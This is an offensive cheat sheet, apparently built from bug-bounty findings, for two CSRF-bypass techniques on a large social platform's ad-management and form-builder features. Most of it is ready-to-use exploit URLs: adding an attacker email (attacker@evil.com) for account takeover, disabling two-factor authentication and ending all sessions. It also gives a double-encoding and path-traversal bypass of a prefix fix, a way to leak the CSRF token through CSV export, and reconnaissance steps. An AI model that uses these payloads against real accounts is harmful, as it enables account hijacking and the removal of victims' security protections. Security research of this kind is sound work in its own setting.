# Platform Internal Token-Forwarding CSRF Bypass

Some platforms have internal subsystems (ad management flows, form builders, async dialog loaders) that auto-attach user's CSRF token to POST requests dispatched internally. Attacker controlling where these subsystems send their requests = CSRF bypass without touching token directly.

Two variants:
1. **Feature flag / whitelist client-side only** — inject restricted parameters to enable feature that auto-injects platform CSRF token into outbound POSTs
2. **Dialog/async proxy endpoint** — attacker-controlled redirect parameter causes platform's async system to forward authenticated POST (including CSRF token) to attacker-chosen endpoint

---

## Variant 1: Client-Side Feature Flag Bypass (Token Auto-Injection)

Platforms supporting "continued flow" features auto-append CSRF token to every outbound POST. Access may be whitelist-restricted but if restriction is client-side only → bypass by injecting feature's JSON keys directly into API request.

**How to identify:**
- Find "whitelisted users" or "beta" features in docs or JS source
- Query existing resource listings as JSON for undocumented config keys
- Test whether those keys can be added when creating new resource via API

**Exploitation flow:**
1. Discover restricted feature config keys from platform's JSON response
2. Add keys with modified values to API request for new resource (bypasses client-side whitelist)
3. Configure form/flow to POST to sensitive endpoint:
   ```
   Endpoint: /ajax/settings/timeline/review.php
   Body: tag_approval_enabled=0
   Final URL: /ajax/settings/timeline/review.php?tag_approval_enabled=0&__a=1
   ```
4. Victim interacts with feature → platform's post method sends authenticated POST with victim's CSRF token

**Bonus — CSRF token exfiltration via field naming:** Name form field same as platform's CSRF token field (e.g., `fb_dtsg`) → actual token value included in CSV export → leaks to attacker.

---

## Variant 2: Async Dialog/Proxy Endpoint with Attacker-Controlled Redirect

Platform endpoint triggers async POST to internal URL specified by query parameter. Async POST dispatched with user's full auth context including CSRF token.

**Exploitation:**

```
# Language change (PoC)
/ads/manage/home/?show_dialog_uri=/ajax/settings/account/language.php?new_language=fa_IR

# Add attacker email (ATO)
/ads/manage/home/?show_dialog_uri=/settings/email/add/submit/?new_email=attacker@evil.com

# Disable 2FA
/ads/manage/home/?show_dialog_uri=/ajax/settings/security/approvals.php?just_enabled_approvals=0

# Logout all sessions
/ads/manage/home/?show_dialog_uri=/ajax/settings/security/sessions/stop_all.php
```

**Fix bypass via double encoding (`%253F` trick):**

If fix restricts parameter to specific path prefix (e.g., `/ads/manage/error/graydisabled/?`):

```
/ads/manage/home/?account_id&show_dialog_uri=%2Fads%2Fmanage%2Ferror%2Fgraydisabled%2F%253F%2F..%2F..%2F..%2F..%2F..%2Fsettings%2Femail%2Fadd%2Fsubmit%2F%3Fnew_email%3Dattacker%40evil.com
```

`%253F` double-decodes to `?`, async dialog component strips it → `/../` path traversal escapes restricted prefix.

---

## Reconnaissance

```bash
# Look for features auto-including CSRF tokens in POST requests:
# form builders, workflow tools, ad flows, "continued flow" patterns

# Identify parameters controlling internal URL redirects or async dialog loads:
# show_dialog_uri, redirect_uri, callback_url, action_url, form_action, next, etc.

# Check if whitelist restrictions are enforced server-side
# Test by adding restricted feature keys directly to API requests

# When fix restricts path prefixes, try:
# - Double encoding (%253F trick)
# - Path traversal (/../) to escape prefix
# - Null bytes or other parser differentials
```

## Notes

- Variant 1: client-side feature restrictions with no server-side enforcement = bypassable by injecting restricted JSON keys to API
- Variant 2: any platform proxy forwarding authenticated POSTs based on attacker-controlled parameters = CSRF bypass primitive
- When testing prefix-restricted redirect params, always try double encoding + path traversal before concluding fix complete
